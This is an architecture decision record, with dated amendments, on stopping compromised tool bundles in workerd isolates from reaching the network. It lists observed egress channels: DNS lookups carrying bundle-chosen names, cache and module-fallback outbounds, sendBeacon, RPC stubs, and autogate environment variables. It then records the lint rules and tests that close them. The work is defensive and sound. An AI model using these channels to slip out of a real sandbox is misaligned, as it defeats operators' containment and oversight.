---
title: "ADR-0013: Slice-grant enforcement via V8 isolate + service-binding-as-syscall"
status: Accepted (2026-05-10)
date: 2026-05-10
tags: [security, vault, slice-grant, bundle, prompt-injection, isolate, workerd]
supersedes_framing: []
threat_model: docs/security/threat-model.md
imports_from:
  - notme/docs/design/009-identity-gated-runtime.md
  - notme/docs/design/007-secretless-local-proxy.md
---

## Amendment 2026-12-05 — a Worker that sets no `globalOutbound` is not without one

**One mechanism in the Decision below is wrong, and it is the one that was to
keep a compromised bundle off the network.** The Decision says a tool
bundle's Worker has no network exit because its config sets no
`globalOutbound`, and that `fetch()` is then undefined. Neither holds in
workerd. The rest of the Decision stands as the design: a bundle reaches
what its config gives it, and its only exits are its bindings. "What is
still open", below, says which parts of that no rail checks yet.

### What workerd does

Five things about the workerd this repository pins (1.20260511.1). The
first three were watched on it. (4) and (5) say which of theirs were, and
the schema's own words are quoted where it has them.
*(2026-12-06: that was the workerd `package.json` named. The image was
built with another release, 1.20250718.0, until
[ADR-0001](0001-workerd-mcp-gateway.md)'s amendment of that date made the
repository resolve one. The hold was watched on the older release that day,
and it held.)*

1. **Every Worker has a global outbound.** The schema gives the field a
   default:

   ```capnp
   globalOutbound @6 :ServiceDesignator = "internet";
   # Where should the global "fetch" go to? The default is the service called "internet", which
   # should usually be configured to talk to the public internet.
   ```

   and says of that service, on `Config.services`: "If you do not define any
   service called "internet", one is defined implicitly, representing the
   ability to access public internet servers." So a Worker that sets no
   `globalOutbound` has a global `fetch()`, and it reaches public addresses.
   `fetch` is a function in every case here.

2. **A `network` service that allows nothing still looks names up.** The
   obvious repair is a `globalOutbound` that names a service declared
   `network = ( allow = [] )`. It refuses every connection, and it does not
   stop the lookup: "In the case that the Worker specifies a DNS hostname
   rather than a raw address, these rules are used to filter the addresses
   returned by the lookup" (workerd.capnp, on `Network.allow`). Under
   `strace`, a Worker sent to such a service that called
   `fetch("http://<name>/")` made workerd send a DNS query for `<name>` to
   the host's resolver. A compromised bundle chooses the name, so the query
   carries what it chooses.

3. **A Worker as the global outbound is handed the request, and nothing is
   resolved.** When `globalOutbound` names a Worker, `fetch()` is answered by
   that Worker's handler, and `connect()` fails ("Incoming CONNECT on a
   worker not supported"). Under the same trace workerd made no network call
   for the Worker's requests, for an address or for a hostname: the one
   socket it opened was the one it listens on.

4. **The global outbound is not the only way out that is not a binding.**
   The schema's `Worker` has six more fields that send something of the
   Worker's somewhere, or make it a copy of another Worker:

   - `cacheApiOutbound`: "Where should cache API (i.e. caches.default and
     caches.open(...)) requests go?" A Worker whose global outbound was the
     no-network Worker, given a `cacheApiOutbound`, reached a listener
     through `caches.default`. With the field unset, every cache call
     threw "No Cache was configured" and nothing was requested.
   - `tails` and `streamingTails`: "List of tail worker services that
     should receive tail events for this worker." Not run here.
   - `moduleFallback`: the schema gives it no comment. With the field set
     workerd starts only under `--experimental`, and then an `import()` of
     a module the Worker does not have made workerd send the specifier the
     Worker wrote to that address.
   - `containerEngine`: its `localDocker` member is "Use local Docker
     daemon for container operations." Not run here.
   - `inherit`: "Inherit the configuration of some other Worker by its
     service name. This Worker is a clone of the other worker", with that
     Worker's bindings unless it overrides them. Not run here.

5. **A binding is not always a named peer.** The Decision treats a binding
   as a capability the config grants on purpose, and Inv 4, Inv 12 and
   Inv 16 read three kinds of it: `service`, `durableObjectNamespace` and
   `text`. The schema's `Binding` has nineteen more members, and some are
   ways out in themselves. None was run here; these are the schema's words:

   - `kvNamespace`, `r2Bucket`, `queue`, `analyticsEngine` and
     `hyperdrive` each take a `ServiceDesignator`: the binding's requests
     go to the service it names.
   - `fromEnvironment`: "Takes the value of an environment variable from
     the system."
   - `wrapped` has `innerBindings`, a list of bindings of its own.
   - `workerLoader`: "A binding representing the ability to dynamically
     load Workers from code presented at runtime."
   - `workerdDebugPort`: "A binding that provides a connect() method to
     dynamically connect to any workerd instance's debug port."

   A `durableObjectNamespace` binding can also name another Worker's class
   (`serviceName`), which reaches that Worker's objects.

### Corrected decision

A cluster-tier Worker's `globalOutbound` names **the no-network Worker**, the
service entry that `cli/lib/cluster/workerd-no-network.mjs` writes. It is a
Worker with one inline module that answers every request with a 403, no
binding, and its own `globalOutbound` set to itself. Its config is what
keeps it from reaching anything, not its code: whatever its module did, it
has nowhere to send it.

A cluster-tier Worker also sets no field of workerd's `Worker` beyond the
ones a rail reads or that say what it runs: its code, its compatibility
date, its bindings and its `globalOutbound`. *(Corrected 2026-12-06: this
said "its compatibility date and flags". A cluster-tier Worker sets no
flag. See the 2026-12-06 amendment.)* That leaves out the six fields of (4). It also leaves out the three that declare Durable Objects
and where they are stored: the Decision's "No disk bindings" row gives a
tool bundle's Worker no storage, and no rail held that row. A field a later
workerd adds is left out until someone has read what it does.

Its bindings are of the two kinds a rail reads for this tier: a `service`
binding and a `text` binding. A `durableObjectNamespace` binding is not
one, because the Worker has no Durable Objects of its own to bind. A kind
is added to the two when an invariant reads it.

Each statement below that said otherwise is corrected in place, and marked.

### What holds it

- **Inv 1** (`lint/bundle-isolation.mjs`) used to read a Worker with no
  `globalOutbound` as a Worker with no egress, and pass it. It now reads the
  config with the schema's default written in, and requires a cluster-tier
  Worker's global outbound to be the no-network Worker. *(Corrected
  2026-12-06: this said the rail "evaluates the no-network entry, and
  requires a cluster-tier Worker's global outbound to equal that entry
  field for field", which compared an entry a config declared by hand. The
  emitter writes the entry now, and a config declares none. See the
  2026-12-06 amendment.)* A `network` service is refused whatever it
  allows, as are an external server, another Worker, a disk and a name the
  config does not declare.
- Inv 1 also evaluates a Worker that sets nothing, and refuses a cluster-tier
  Worker any field outside the ones named above that is not as that Worker
  has it. The rail holds no list of the fields it refuses, so a new one
  needs no change to be refused.
- **Inv 17**, new with this amendment, refuses a cluster-tier Worker a
  binding of any kind but the two. It lists no kind it refuses either. Its
  test sets each of the twenty other members of the pinned schema's
  `Binding`.
- `lint/test/workerd-global-outbound.test.mjs` runs the pinned workerd. A
  Worker with no `globalOutbound` reaches what the service called "internet"
  allows, and nothing when that service allows nothing. A Worker sent to
  the no-network Worker is answered by it, and a listener it names accepts
  no connection. A Worker's cache API throws when its config names no
  service for it, and dials the service when it names one.
- `lint/test/workerd-config.test.mjs` holds the schema sentences quoted in
  (1) and (2) to the pinned schema's text, with the list of fields whose
  default `capnp eval` leaves out and what it prints for a Worker that sets
  nothing. A workerd that changes one fails there.

The lookup in (2) is not held by a test: watching a resolver takes
privileges a test run does not have. *(Corrected 2026-12-06: watching
workerd's own system calls takes none, and
`lint/test/workerd-network-calls.test.mjs` does it for Workers held to the
no-network Worker. The lookup is still not run by a test, because every run
would send a query to a resolver. See the 2026-12-06 amendment on dates.)*
The schema's sentence is held instead,
and the form is refused, which is the safe side to be wrong on. The same
goes for the fields of (4) other than `cacheApiOutbound`, and for the
bindings of (5): each is refused on the schema's words, without a run that
shows what it reaches.

### What this exposed

No cluster-tier Worker has shipped. `config.capnp` declares one Worker, the
gateway, which is hypervisor tier and is meant to reach the network. The
demo (`test/security/prompt-injection.test.ts`) listed the absent `fetch()`
as a guarantee it documented and did not test. The false premise was in
this ADR, in Inv 1 and in that comment, and in no configuration that ran.

### Where the premise came from

The Decision adopted the mechanism from the design it imports (Context,
item 2), and nothing in this repository ran workerd on it.
`lint/test/workerd-global-outbound.test.mjs` is that run.

### What is still open

Inv 1 and Inv 17 are about the ways out of a cluster-tier Worker. Three
things beside them are not read:

- **A Worker's compatibility flags.** Inv 1 lets them pass. A flag changes
  what the Worker's APIs do; the services they reach are the ones the
  fields above wire. *(Decided 2026-12-06: a cluster-tier Worker sets none.
  The second sentence was wrong: one flag has workerd reach for a name that
  no field wires. See the 2026-12-06 amendment.)*
- **What a `text` binding says.** Inv 16 reads it for an address and for
  nothing else, as the rail's header has always said.
- **Nothing writes the no-network Worker into a config yet.** No
  cluster-tier Worker exists to name it. The emitter writes it with the
  first Worker a host is given
  ([ADR-0089](0089-workerd-is-a-runtime-inside-a-placed-bundle.md)).
  *(Built 2026-12-06: the emitter writes it into every config, whether or
  not a Worker names it. See the 2026-12-06 amendment.)*

The exemption of the hypervisor tier is unchanged. Its Workers are the ones
[ADR-0011](0011-hypervisor-bundle-boundary.md) puts in charge of mediating
trust, and Inv 3 holds each to a written rationale.

## Amendment 2026-12-06 — the no-network Worker is written into every config, and a cluster-tier Worker sets no compatibility flag

The 2026-12-05 amendment left three things open. This one decides two of
them and adds one that stays open. They were decided while building the
first config in which a host runs a Worker for another bundle
([ADR-0089](0089-workerd-is-a-runtime-inside-a-placed-bundle.md)).

### What workerd does

Five more things about the pinned workerd (1.20260511.1), each watched on
it. `lint/test/workerd-start.test.mjs` runs the first four on every gate,
and (5) says why it does not run the fifth.

1. **Two services of one name stop it.** It says `Config defines multiple
   services named "no-network".` and exits.

2. **An experimental flag stops it, unless it is started with
   `--experimental`.** Without the option it says "The compatibility flag
   unsafe_module is experimental and may break or be removed in a future
   version of workerd. To use this flag, you must pass --experimental on
   the command line." With the option, the Worker serves. The gateway is
   started with it (its `args` in `cluster.toml`), and any host's `args`
   may hold it (`insideHostHold`, `cli/lib/cluster/hosts.mjs`). So inside
   the gateway workerd keeps no flag from a Worker.

3. **A Worker with no compatibility date stops it.** It says `Worker must
   specify compatibilityDate.` It also refuses a date later than the
   binary knows, and names the newest one it takes. It serves a Worker
   dated `2020-01-01`.

4. **A date gives a Worker what a flag does, without naming it.** A Worker
   dated `2020-01-01` has no `navigator` global. The same Worker with
   `compatibilityFlags = ["global_navigator"]` has one, and so does a
   Worker that sets no flag and is dated as the workerd package's export
   says (`2026-05-11`).

5. **A flag can have workerd reach out on its own.** A Worker whose one
   module is JavaScript was given `compatibilityFlags = ["python_workers"]`.
   Its global outbound was the no-network Worker, and the config's service
   called "internet" allowed nothing. As it started, before any request,
   workerd looked up `pyodide-capnp-bin.edgeworker.net`. The lookup failed
   where this was run, and workerd exited on it. The flag is not one of
   (2)'s: workerd was started without `--experimental`. No test runs this,
   because it would have workerd ask a resolver for that name on every
   run.

### Decision

**The emitter writes the no-network Worker into every config.**
`emitConnectionBindings` (`cli/lib/cluster/workerd-bindings.mjs`) writes the
entry at the services marker, after the connections' services, whether or
not a Worker names it. The emitter does not parse `config.capnp`, because
the image is built with no capnp compiler, so it cannot see which Workers
name the entry. A condition would be one the emitter and the rails could
read differently, and the entry would then be missing from a config whose
Worker names it. On the pinned workerd a Worker nothing names cost about
1.5 MB of resident memory, and no start time that could be measured.

A cluster-tier Worker writes `globalOutbound = "no-network"`, and its config
declares nothing for that. A service of the name declared by hand is
refused. By (1) the config would not start with one.

**A cluster-tier Worker sets no compatibility flag.** The 2026-12-05
amendment let flags pass, reasoning that a flag changes what a Worker's
APIs do and that the services those reach are wired by the Worker's fields.
(5) is a flag for which that is false, and it was found without a search.
What a flag reaches is known only by reading that flag. None has been read,
so none is set. A flag is admitted the way a binding kind is added to
Inv 17: when what it turns on has been read, and run where it opens
something. By (2), workerd is no check on this inside the gateway.

### What holds it

- **Inv 16 (a)** refuses a service named `no-network` in `config.capnp`,
  whatever it is, and says to remove it. The rails read each cluster
  directory's rendered `gateway/config.capnp`, the config the gateway's host
  runs ([ADR-0090](0090-the-gateway-runs-what-its-cluster-directory-declares.md)
  §8), and require one service of that name in it: the emitter's entry, as
  `capnp eval` prints it.
- **Inv 1** requires a cluster-tier Worker's global outbound to name that
  service, with no entrypoint and no props. It no longer compares a
  declared service to the entry, because no config declares one.
- **Inv 1** refuses `compatibilityFlags` on a cluster-tier Worker as it
  refuses every field it does not name. An empty list is refused too.
- `cli/test/cluster/gateway-config.test.mjs` (`gen/test/emit-workerd-config.test.mjs`
  until [ADR-0090](0090-the-gateway-runs-what-its-cluster-directory-declares.md))
  takes one declaration of a host that runs a cluster-tier Worker for another
  bundle. The rail accepts it, its config is written, and the pinned workerd
  runs that config. A
  request the host forwards over the generated binding reaches the Worker.
  The Worker's `fetch()` is answered by the no-network Worker and its
  `connect()` fails, and the listener both named accepts no connection.
  The same run reaches that listener through one of the host's own
  connections first, so the listener was there to be reached.
- `lint/test/workerd-start.test.mjs` runs (1) to (4).

### What is still open

- **A Worker's compatibility date.** Inv 1 lets it through unread. By (3)
  it cannot be refused as the flags are, and by (4) it does what a flag
  does. So what (5) shows of one flag may be true of a date, and what each
  date turns on has not been read. The hold is run at one date, the one
  the workerd package exports, and at no other. Two rules were considered
  and not written. Holding every cluster-tier Worker to the date the tests
  run at would give each one workerd's new defaults on the day the pin
  moves, which a compatibility date exists to prevent. Holding it to no
  earlier than some date would be a number with no reading behind it.
  What closes this is admitting a date as a flag is admitted: when each
  flag it turns on has been read. Which flags those are can be had from
  the binary. The pinned workerd tells a Worker the flags it runs under
  (`Cloudflare.compatibilityFlags`): asked at the date the package
  exports it named 83 of its 143 as on, and at `2020-01-01` one. What
  each of them reaches has not been read. *(Decided 2026-12-06, in the
  amendment on dates below: each of the 83 has been read, and a date is
  admitted when every flag workerd turns on at it has been.)*
- **What a `text` binding says.** Unchanged from the 2026-12-05 amendment.

## Amendment 2026-12-06 — a cluster-tier Worker's compatibility date is read by the flags it turns on

The amendment above left a Worker's compatibility date open, and said what
would close it: admitting a date as a flag is admitted, when each flag it
turns on has been read. This amendment does that. It also puts workerd's own
system calls under watch, which the 2026-12-05 amendment said a test could
not do.

### What workerd does

Eight more things about the pinned workerd (1.20260511.1). Each was watched
on it, except where it says something was read in workerd's source at that
version's tag.

1. **It tells a Worker the flags it runs under.**
   `Cloudflare.compatibilityFlags` is an object with a key for each flag, by
   the name that sets it, and whether the flag is on for that Worker. Its
   source builds the object from the Worker's own flags
   (`src/workerd/api/global-scope.c++`, `Cloudflare::getCompatibilityFlags`).
   It leaves out the flags the schema marks experimental unless the Worker
   sets `experimental`, which takes `--experimental` on the command line,
   and it leaves out the names that only turn a flag off. A Worker that sets
   no flag is told of 143 flags, and one that sets `experimental` of 175. At
   every date asked, the two agree on each of the 143, and of the other 32
   only `experimental` itself is on.

2. **A date turns flags on, and a later date turns on more.** Asked this
   way, a Worker dated `2020-01-01` runs under one flag
   (`r2_public_beta_bindings`). One dated as the workerd package's export
   says (`2026-05-11`) runs under 83. The binary takes dates up to
   `2026-05-18`, and from `2026-05-14` a Worker runs under one more,
   `workflows_preserve_non_retryable_error_message`.

3. **It refuses a date three ways.** One it cannot read: `Invalid
   compatibility date: not-a-date`. It refuses `1999-12-31` and `3000-01-01`
   the same way, and takes `2026-02-30`, so the day is not checked against
   the month. One later than the binary was built to take: `This Worker
   requires compatibility date "2026-05-19", but the newest date supported
   by this server binary is "2026-05-18".` And one ahead of the clock:
   "Can't set compatibility date in the future". That last was read in its
   source and not watched, because the pinned binary's newest date has
   passed. The comment beside it
   (`src/workerd/io/compatibility-date.c++`) says "workerd is built with
   MAXIMUM_COMPATIBILITY_DATE set a little bit into the future, so that the
   build can support setting the compat date to today until the next release
   is ready."

4. **One flag a date turns on gives a Worker another way to ask for a
   URL.** `global_navigator` adds the global `navigator`, and
   `navigator.sendBeacon()` makes a request. Its source has it call the
   Worker's global `fetch()` (`Navigator::sendBeacon`), so the request goes
   where the Worker's global outbound sends it. A Worker named as another's
   global outbound received `POST …/beacon` from it. A Worker dated
   `2020-01-01` has no `navigator`. In all, the later date adds eleven names
   to a Worker's global scope and removes one (`importScripts`), and adds
   `exports` to the `ctx` its handlers are given.

5. **One gives the stub of a service binding every method of the Worker it
   is bound to.** Under `rpc`, a call of any name on the stub is a call to
   the bound Worker's entrypoint. A caller dated `2020-01-01` has no such
   method on its stub. A caller dated `2026-05-11` reaches each method the
   entrypoint has, whether the entrypoint is a class or a plain object, even
   when the bound Worker is dated `2020-01-01`. A name the entrypoint has no
   method for is rejected.

6. **One gives a Worker stubs for its own exports.** Under
   `enable_ctx_exports`, `ctx.exports` has a key for each thing the Worker's
   module exports. An entrypoint is a stub that calls it. A Durable Object
   class is a stub with no method that reaches an object of the class.

7. **Running Workers held to the no-network Worker, it dials nothing.**
   workerd was run under `strace`, which wrote down every `connect()`,
   `sendto()`, `sendmsg()` and `sendmmsg()` it or a thread of it made, from
   its first instruction to its exit. With three held Workers, of the two
   dates the tests run at, each asked by every way a Worker has for a
   listener's address and for a hostname no resolver has, strace wrote
   nothing. With one more Worker, sent to a service that allows loopback,
   it wrote the `connect()` calls to the listener's port. Watched the same
   way, a Worker sent to a `network` service that allows nothing made
   workerd send the hostname to the host's resolver, and make none of those
   calls when it named an address. That is (2) of the 2026-12-05 amendment,
   seen again.

8. **A Worker's code is Python only under a flag.** workerd refuses a
   Python module on a Worker that does not set `python_workers`: "The
   python_workers compatibility flag is required to use Python." It reports
   that flag, and at neither date the tests run at is it on. A Python
   requirement beside JavaScript code is taken, and has workerd dial
   nothing.

### Decision

**A cluster-tier Worker's compatibility date is admitted when every flag the
pinned workerd turns on at that date has been read for what it reaches.** A
flag has been read when it is written in `lint/lib/workerd-flags.mjs`, with
what it changes, under the reason that leaves the Worker no way out but its
bindings. The 83 flags of (2) are there, under eight reasons:

| Reason | Flags | Why the Worker is still held |
|---|---|---|
| `isolate` | 42 | It changes what an API does inside the isolate. Nothing leaves the Worker for it. |
| `request` | 15 | It changes what is in a request, a response or an event. A request still goes where the global outbound or a binding sends it. |
| `outbound` | 1 | It is another way to ask for a URL with no binding, and the request is handed to the global outbound as `fetch()`'s is (4). |
| `elsewhere` | 7 | By the schema's account it is read by Cloudflare's own proxy, control plane or asset Worker, and not by a workerd a host runs. |
| `binding` | 10 | It changes a kind of binding, or a field, that Inv 17 and Inv 1 refuse a cluster-tier Worker. |
| `stub` | 3 | It changes the stub of a `service` binding, which reaches the service that binding names (5). |
| `python` | 4 | It changes what a Python Worker does, and a cluster-tier Worker is not one (8). |
| `exports` | 1 | It gives the Worker stubs for its own exports (6). |

Which flags a date turns on is asked of workerd, and not worked out from its
schema. The rail starts the pinned workerd on two Workers of the date, one
that sets no flag and one that sets `experimental`, and reads what each is
told (1). The second is told of every flag, and the rail refuses a date at
which the two disagree. *(Since 2027-01-01 each Worker is told of every flag,
so the rail starts one: the amendment of that date.)* It asks once for each
date a cluster-tier Worker is
written on, and a config with no such Worker starts no workerd. The npm
package does not ship the schema the flags are declared in, so the binary is
the one account of them a checkout has.

A date workerd will not start a Worker of is refused, in workerd's words. A
Worker with no date is refused. A flag is still refused where a Worker names
it: one comes on for a cluster-tier Worker only by a date, and only once it
has been read. So a flag that no date turns on is never on for one, and
`nodejs_compat` is such a flag.

*(Amended 2027-01-01, in the amendment of that date: the list is held at a
date of this repository's own, and not at the package's.)*
**The list is held to the date the workerd package names, and not to the
newest date the binary takes.** By (3) workerd refuses a date ahead of the
clock, and a binary takes dates later than the day it was built. A test
written on the binary's newest date would fail on the day a pin moved, and
pass some days later with nothing changed. The package's date is the day the
package was built, so the clock has always reached it. The cost is the days
between the two: on this pin a Worker dated `2026-05-14` to `2026-05-18` is
refused, for the one flag of (2) that nobody has read.

When the pin moves, the package's date moves with it, and the test that
holds the list to the binary fails until each flag the new date turns on has
been read and written. A Worker's own date does not move. The earlier
amendment rejected holding every Worker to the date the tests run at,
because that would give each Worker workerd's new defaults on the day the
pin moved. This rule keeps the Worker's date and moves the reading.

### What holds it

- **Inv 1** asks workerd about each cluster-tier Worker's date. It refuses
  the Worker for each flag the date turns on that is not in the list, by
  name; for a date workerd refuses; and for no date. It says how many dates
  it asked about.
- `lint/test/workerd-flags.test.mjs` holds the list to the binary both ways
  at the package's date: no flag that is on is missing from it, and none in
  it is off. It holds (1), the refusals of (3) that can be watched, the
  names (4) adds to the global scope and to `ctx`, the members of
  `navigator`, and (5) and (6).
- `lint/test/workerd-global-outbound.test.mjs` runs every way a Worker has
  of asking with no binding, at both dates, for a Worker that sets no
  global outbound, one sent to a service that allows loopback, one sent to
  the no-network Worker, and one sent to a Worker that records what it is
  handed. The last is where the beacon of (4) is seen.
- `lint/test/workerd-network-calls.test.mjs` runs (7) for the held Workers
  and for the control. It needs Linux and an strace that may trace a child,
  and is skipped elsewhere, with the reason. CI's `lint` and `verify` jobs
  install strace and set `CLOISTER_STRACE_REQUIRED=1`, under which it fails
  instead.
- `lint/test/workerd-start.test.mjs` runs the refusal of (8).
- `lint/test/bundle-isolation.test.mjs` has the rail admit the package's
  date and an early one, refuse a Worker with no date and one whose date
  workerd refuses, and say of the binary's newest date what workerd's
  report for it says.

### What is still open

- **Most flags were read, not run.** The 57 flags under `isolate` and
  `request` rest on what workerd's schema says each changes. The ones run
  are the ones whose reading says they open something: (4), (5) and (6).
  (7) watches the requests the tests make at both dates, and not every API
  those flags touch.
- **The fields of workerd's `Config` beside `services` and `sockets`.**
  `v8Flags`, `extensions` and `autogates` act on every Worker in the
  process, and no rail reads them. An autogate changes what workerd does,
  and no Worker's flags or date name it. This is the same gap one level up,
  and it is the next thing to close. *(Decided 2026-12-09, in the amendment
  below: a config sets no other field, Inv 21.)*
- **A Worker's modules.** Inv 1 lets a Worker's code through unread, by kind
  as well as by content. (8) is why the two Python kinds open nothing on
  this workerd. A kind a later workerd adds is not refused. *(Decided
  2026-12-09, in the amendment below: a cluster-tier Worker's modules are of
  the six kinds the rail reads, and a module of any other is refused, by
  Inv 1.)*
- **What a Worker can import.** The modules workerd builds in
  (`cloudflare:sockets` and the rest) are listed nowhere a test can read. A
  flag that adds one is a flag, so it is in the list or refused. What each
  module offers is not held, as the global scope is in (4).
- **A flag the report does not name.** The report has a key for each field
  of the schema that has a name to set it by. At the pinned tag two fields
  have none. Both are obsolete, and nothing turns them on. That was counted
  by hand in the source: a later workerd that added such a field would have
  a flag the rail does not see.
- **An edge inside a host gives its caller every method.** By (5), a binding
  to a Worker a host runs reaches each method of the entrypoint it names,
  and not `fetch()` alone. What a hosted Worker offers its callers is its
  entrypoint's to decide, and no declaration says it
  ([ADR-0089](0089-workerd-is-a-runtime-inside-a-placed-bundle.md) §4).
- **The watch of (7) runs on Linux.** A developer on another system runs the
  other tests and not that one. CI runs it.
- **A beacon cannot be awaited.** `sendBeacon()` returns once its request is
  handed over. That workerd dials nothing for a held Worker's beacon is read
  when workerd is stopped, after every Worker has answered for its other
  requests. Where a beacon goes is what the recording Worker shows.
- **What a `text` binding says.** Unchanged from the 2026-12-05 amendment.

## Amendment 2026-12-09 — what workerd applies to every Worker in its process is read

The amendment above left two things open a level up from a Worker's fields:
the fields of workerd's `Config` beside `services` and `sockets`, and the
kinds of a Worker's modules. This one decides both. It also reads a variable
workerd takes from its own environment, which turns on what an autogate
does.

### What workerd does

Four more things about the pinned workerd (1.20260511.1), each watched on
it.

1. **An autogate is on for every Worker in the process.** A gate turns on a
   code path of workerd itself. The pinned workerd has one a Worker can ask
   about, `workerd-autogate-test-workerd`, through `isTestAutogateEnabled()`
   of the module `workerd:unsafe`, which it gives a Worker under the
   experimental flag `unsafe_module`. Named in the config's `autogates`, the
   gate was on for each of two Workers, and neither named it. `workerd serve
   --help` names no option for one.

2. **WORKERD_ALL_AUTOGATES in its environment turns every gate on, whatever
   its value.** With the variable set to `1`, `0`, `false` or the empty
   text, the test gate was on. With an environment that does not hold it,
   the gate was off. No config names the variable, and no Worker does.

3. **It takes a gate's name it does not know.** Given
   `workerd-autogate-no-such-gate`, it served and said nothing. Given a name
   without that prefix, `no-prefix-gate`, it wrote "Autogate configuration
   includes gate with invalid prefix." and served all the same. So a
   config's `autogates` cannot be read against the gates the pinned workerd
   has: a name no gate has today may be one a later workerd turns on.

4. **A config is read as a Worker is.** `capnp eval` prints a `Config` that
   sets nothing as `structuredLogging`, false, and nothing else, and a
   Worker's module that sets nothing as its union's first member, an
   `esModule` of the empty text. A list written empty is printed as set.
   This is (1) of the 2026-12-05 amendment, for two more types.

The other fields are the schema's to describe. `v8Flags` are passed to V8,
and "can have all sorts of wild effects including completely breaking
everything". `extensions` "provide capabilities to all workers", as modules
each Worker may import. `structuredLogging` and `logging` set how workerd
writes its logs.

### Decision

**A config sets `services` and `sockets`, the fields the rails read, and
leaves every other field of workerd's `Config` as the schema has it unset.**
*(Since 2027-01-01 it says `tracing = ()` too: the amendment of that date.)*
This is Inv 21, and it holds every config the rails read, whatever the tier
of the Workers in it. What a field of `Config` does, it does to every Worker
in the process, and the gateway's own is one of them: by (1) an autogate
changes what workerd does for the gateway's Worker as for any other. Every
config the rails read holds the gateway's Worker, which is hypervisor-tier,
and the no-network Worker, so a rule held only where a cluster-tier Worker
runs would hold none of them today.

The fields are not listed, as a Worker's are not under Inv 1: a field a
later workerd adds is refused when a config sets it. A field comes to be
admitted as a flag does, once what it does to the Workers in the process
has been read and written, here and in the rail.

**A cluster-tier Worker's modules are code and data: an ES module, a
CommonJS module, text, data, Wasm or JSON.** This is Inv 1, which reads a
module's kind as it reads a Worker's fields: the kind is a member of the
schema's union, printed as a field (4), and a member outside those six is
refused by name, with no list of them. That refuses `pythonModule`,
`pythonRequirement`, `obsolete` (the place the schema keeps for a kind it
retired), and any kind a later workerd adds. (8) of the amendment above is
why the Python kinds open nothing on the pinned workerd, and that is what
one workerd does: a requirement is a package workerd installs, in the
schema's words, "prior to the execution of the worker".

**What workerd reads from its environment is held where a placement gives
the environment.** A placement writes a Worker host's variables through one
function, `placedEnvRows` (`cli/lib/cluster/hosts.mjs`): the values of its
configuration, and nothing else. Compose does, and so do the Kubernetes and
Knative workloads `cluster lower` writes. The render refuses a value the
config takes from no binding ([ADR-0090](0090-the-gateway-runs-what-its-cluster-directory-declares.md)
§5), so an env row named WORKERD_ALL_AUTOGATES is refused, and
`lint:binding-parity` refuses a binding that no code reads. The image sets
`CLOISTER_DATA` and nothing else (`apko.yaml`).
*(2026-12-20: and `SSL_CERT_FILE`, which names the file its certificates are
in. See the amendment of that date.)*

### What holds it

- **Inv 21** refuses a config that sets a field of `Config` beside
  `services` and `sockets`, by the field's name, in each cluster directory,
  and says how many Workers that config's process runs.
- **Inv 1** refuses a cluster-tier Worker's module of a kind it does not
  read, by the kind's name.
- `lint/test/workerd-start.test.mjs` runs (1) to (3).
- `lint/test/workerd-config.test.mjs` holds (4), and that a field or a kind
  a later workerd adds is named.
- `lint/test/bundle-isolation.test.mjs` has the rail refuse each field of
  `Config` beside the two, a list written empty included, and each kind of
  module it does not read, and admit a Worker with a module of each kind it
  reads.
- `cli/test/cluster/gateway-config.test.mjs` has the render refuse an env
  row named WORKERD_ALL_AUTOGATES, its value empty, on the gateway's host.
- `dev/test/serve-local.test.mjs` has a run on a developer's host give
  workerd what a placement writes for the gateway's host, and nothing else
  of the shell's (2026-12-10). `task serve:local` gave it the shell's
  environment with the declared values set over it, so a variable workerd
  reads reached it from the shell. Asked through a getenv probe on Linux,
  the pinned workerd reads WORKERD_ALL_AUTOGATES, WORKERD_GC_STRESS,
  KJ_CLEAN_SHUTDOWN, SSL_CERT_FILE and SSL_CERT_DIR, which name the
  certificates it trusts, TZ, the locale's variables and ICU's, and the
  tuning variables of the libraries it carries. No placement writes one of
  them, and now neither does that run. The time zone and the certificates
  it finds without them are the host's files, as the image's are its own.
  *(2026-12-20: that run now hands on `SSL_CERT_FILE` and `SSL_CERT_DIR`,
  and the image sets the first. See the amendment of that date.)*

### What is still open

- **Which variables workerd reads, by name.** The chain above holds a
  variable by what the gateway's code reads, and not by what workerd
  reads. Code that read a binding under a name workerd also takes from its
  environment would have the placement set it. Which names workerd takes is
  listed nowhere a test can read, as the modules it builds in are not. The
  probe above lists the names one run on Linux asked for, a floor: it sees
  a name asked through getenv on a path that run took, and nothing a run on
  another system asks.
- **What a Worker can import.** Unchanged from the amendment above.
- **What a `text` binding says.** Unchanged from the 2026-12-05 amendment.

## Amendment 2026-12-20 — the gateway's own way out is workerd's `internet`, declared whole, and each place says where its certificates are

**The gateway could ask for no `https://` URL under workerd, and no rail
read the service it asks through.** The amendments above hold a
cluster-tier Worker to no network. A hypervisor-tier Worker is exempt from
that, and what it requests with no binding goes to the service `internet`.
`config.capnp` declared that service by its addresses alone,
`network = ( allow = ["public"] )`. On the pinned workerd that is a service
with no TLS, so every `https://` URL the gateway asked for failed before
anything was dialled. The gateway asks for one when the vault sends a
credential to the upstream it was stored for
([ADR-0082](0082-one-credential-injection-applied-by-the-vault-as-declared.md)).

Two runs of the gateway serve this config: the image, and
`task serve:local`. Cloudflare runs the Worker on its own network, and
wrangler, which the dev launcher and the worker tests run it under, writes
a config of its own.

### What workerd does

Four things about the pinned workerd. `lint/test/workerd-outbound-tls.test.mjs`
runs (1), (3) and (4), and `lint/test/workerd-config.test.mjs` holds (2) to
the schema's text.

1. **A `network` service that sets no `tlsOptions` has no TLS.** A Worker's
   request for an `https://` URL through it throws, and the server sees no
   connection. Its request for an `http://` URL is answered. *(Since
   2027-01-01's workerd the server sees a connection, and nothing sent on
   it.)*
2. **The service workerd defines itself has them.** The schema, on
   `Config.services`:

   ```capnp
   # If you do not define any service called "internet", one is defined implicitly, representing
   # the ability to access public internet servers. An explicit definition would look like:
   #
   #     ( name = "internet",
   #       network = (
   #         allow = ["public"],   # Allows connections to publicly-routable addresses only.
   #         tlsOptions = (trustBrowserCas = true)
   #       )
   #     )
   ```

   A config that declares a service of that name replaces workerd's own,
   whole. Declaring the addresses dropped the `tlsOptions`.
3. **With `trustBrowserCas`, a server is answered when a certificate the
   place trusts signed its own.** When none did, workerd dials the server
   and sends it no request.
4. **Where those certificates are, the schema does not say.** Its words are
   "the CAs that browsers normally trust". Watched under strace, workerd
   reads one file, `/etc/ssl/cert.pem`, and asks one directory,
   `/etc/ssl/certs`, for a file named by a hash of the subject it is looking
   for. In its environment, `SSL_CERT_FILE` names a file in the first one's
   place and `SSL_CERT_DIR` a directory in the second's: given one, workerd
   does not ask for what it replaces. `workerd serve` has no flag for
   either, and the config's own field, `trustedCertificates`, adds
   certificates the config carries. *(Since 2027-01-01's workerd each of the
